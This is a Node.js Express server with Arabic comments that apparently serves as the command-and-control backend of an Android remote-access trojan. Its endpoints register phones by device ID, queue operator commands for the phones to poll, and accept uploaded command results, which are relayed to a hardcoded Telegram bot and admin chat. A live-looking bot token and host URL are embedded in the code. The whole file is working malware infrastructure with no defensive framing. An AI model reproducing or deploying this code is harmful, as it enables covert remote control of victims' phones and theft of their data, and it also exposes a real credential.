const express = require("express");
const { spawn, exec } = require("child_process");
const path = require("path");
const fs = require("fs");

const app = express();
app.use(express.json({ limit: "25mb" }));
app.use(express.urlencoded({ extended: true, limit: "25mb" }));

const PORT = process.env.PORT || 3000;
const BOT_SCRIPT = path.join(__dirname, "bot.py");
const DEVICES_FILE = path.join(__dirname, "devices.json");
const DATA_FILE = path.join(__dirname, "data.json");
const COMMANDS_QUEUE_FILE = path.join(__dirname, "commands_queue.json");

let fileData = {};
if (fs.existsSync(DATA_FILE)) {
  try {
    fileData = JSON.parse(fs.readFileSync(DATA_FILE, "utf8"));
  } catch (_) {
    fileData = {};
  }
}

const BOT_CONFIG = {
  TELEGRAM_BOT_TOKEN: (
    process.env.TELEGRAM_BOT_TOKEN ||
    fileData.token ||
    "8283787648:AAEuv9bAYzN4fW_KCUYqpqZJ_yrBwHZ7Nvw"
  ).trim(),
  TELEGRAM_ADMIN_ID: String(
    process.env.TELEGRAM_ADMIN_ID ||
      fileData.id ||
      "7495054979"
  ).trim(),
  HOST_URL: (
    process.env.HOST_URL ||
    fileData.host ||
    "https://hasan-bot-dkw8.onrender.com"
  ).trim(),
};

function readDevices() {
  if (!fs.existsSync(DEVICES_FILE)) return [];
  try {
    const raw = JSON.parse(fs.readFileSync(DEVICES_FILE, "utf8"));
    return Array.isArray(raw) ? raw : [];
  } catch (_) {
    return [];
  }
}

function writeDevices(devices) {
  try {
    fs.writeFileSync(DEVICES_FILE, JSON.stringify(devices, null, 2), "utf8");
  } catch (e) {
    console.error("خطأ في حفظ devices.json:", e.message);
  }
}

function readQueue() {
  if (!fs.existsSync(COMMANDS_QUEUE_FILE)) return {};
  try {
    const raw = JSON.parse(fs.readFileSync(COMMANDS_QUEUE_FILE, "utf8"));
    return raw && typeof raw === "object" ? raw : {};
  } catch (_) {
    return {};
  }
}

function writeQueue(queue) {
  try {
    fs.writeFileSync(COMMANDS_QUEUE_FILE, JSON.stringify(queue, null, 2), "utf8");
  } catch (e) {
    console.error("خطأ في حفظ commands_queue.json:", e.message);
  }
}

async function notifyAdmin(text) {
  if (!BOT_CONFIG.TELEGRAM_BOT_TOKEN || !BOT_CONFIG.TELEGRAM_ADMIN_ID) return;
  if (typeof fetch !== "function") return;
  try {
    await fetch(
      `https://api.telegram.org/bot${BOT_CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: BOT_CONFIG.TELEGRAM_ADMIN_ID,
          text,
        }),
      }
    );
  } catch (e) {
    console.error("تعذر إرسال إشعار تليجرام:", e.message);
  }
}

let botProcess = null;

function startBot() {
  if (botProcess && !botProcess.killed) {
    return { ok: true, message: "البوت يعمل بالفعل." };
  }

  botProcess = spawn("python3", [BOT_SCRIPT], {
    env: {
      ...process.env,
      ...BOT_CONFIG,
    },
    stdio: "inherit",
  });

  botProcess.on("exit", (code) => {
    console.log(`توقفت عملية البوت برمز الخروج: ${code}`);
    botProcess = null;
  });

  return { ok: true, message: "تم تشغيل البوت." };
}

function getConnectedDevices(callback) {
  exec("ip neigh show 2>/dev/null || arp -a 2>/dev/null", { timeout: 10000 }, (err, stdout, stderr) => {
    if (err && !stdout) {
      return callback(null, stderr || "تعذر جلب الأجهزة المتصلة في هذه البيئة.");
    }
    callback(null, (stdout || "").trim() || "لا توجد أجهزة مسجلة حالياً.");
  });
}

// مسار استقبال بيانات الجهاز عند فتح التطبيق
app.post(["/api/device", "/api/register", "/api/connect", "/api/data"], async (req, res) => {
  const body = req.body || {};
  const devId = String(body.id || body.device_id || body.uid || body.android_id || "").trim();
  if (!devId) {
    return res.status(400).json({ ok: false, error: "معرف الجهاز مطلوب" });
  }

  const name = String(body.name || body.device_name || body.model || "جهاز متصل").trim();
  const now = new Date().toISOString();

  const devices = readDevices();
  const idx = devices.findIndex((d) => String(d.id) === devId);
  const record = {
    id: devId,
    name,
    status: "متصل",
    last_seen: now,
    info: body.info || body.payload || body,
  };

  if (idx >= 0) {
    devices[idx] = { ...devices[idx], ...record };
  } else {
    devices.push(record);
  }
  writeDevices(devices);

  await notifyAdmin(
    `📱 جهاز جديد أو تحديث اتصال عبر التطبيق:\nالاسم: ${name}\nالمعرف: ${devId}\nالوقت: ${now}`
  );

  return res.json({ ok: true, device: record });
});

// مسار جلب الأوامر المعلقة لجهاز معين للتطبيق
app.get(["/api/commands/:devId", "/api/poll/:devId"], (req, res) => {
  const devId = String(req.params.devId || "").trim();
  if (!devId) {
    return res.status(400).json({ ok: false, error: "معرف الجهاز مطلوب" });
  }

  const queue = readQueue();
  const pending = Array.isArray(queue[devId]) ? queue[devId] : [];
  queue[devId] = [];
  writeQueue(queue);

  return res.json({ ok: true, device_id: devId, commands: pending });
});

// مسار استقبال نتيجة تنفيذ الأمر من التطبيق وإرسالها لتليجرام
app.post(["/api/result", "/api/response", "/api/upload"], async (req, res) => {
  const body = req.body || {};
  const devId = String(body.id || body.device_id || body.uid || "غير معروف").trim();
  const action = String(body.action || body.command || "بيانات").trim();
  const resultData = body.result ?? body.data ?? body.output ?? body.payload ?? "";

  const formatted =
    typeof resultData === "string"
      ? resultData
      : JSON.stringify(resultData, null, 2);

  await notifyAdmin(
    `📥 رد من الجهاز (${devId})\nالأمر: ${action}\nالنتيجة:\n${formatted.slice(0, 3500)}`
  );

  return res.json({ ok: true });
});

// مسار لعرض الأجهزة المسجلة بصيغة JSON
app.get("/api/devices", (req, res) => {
  res.json({ ok: true, devices: readDevices() });
});

app.get("/", (req, res) => {
  const devices = readDevices();
  res.send(`<!doctype html>
<html lang="ar" dir="rtl">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1" />
  <title>لوحة إدارة البوت</title>
</head>
<body>
  <h2>لوحة إدارة البوت</h2>
  <p>حالة الخادم: يعمل | عدد الأجهزة المسجلة: ${devices.length}</p>
</body>
</html>`);
});

app.listen(PORT, () => {
  console.log(`الخادم يعمل على المنفذ ${PORT}`);
  startBot();
});

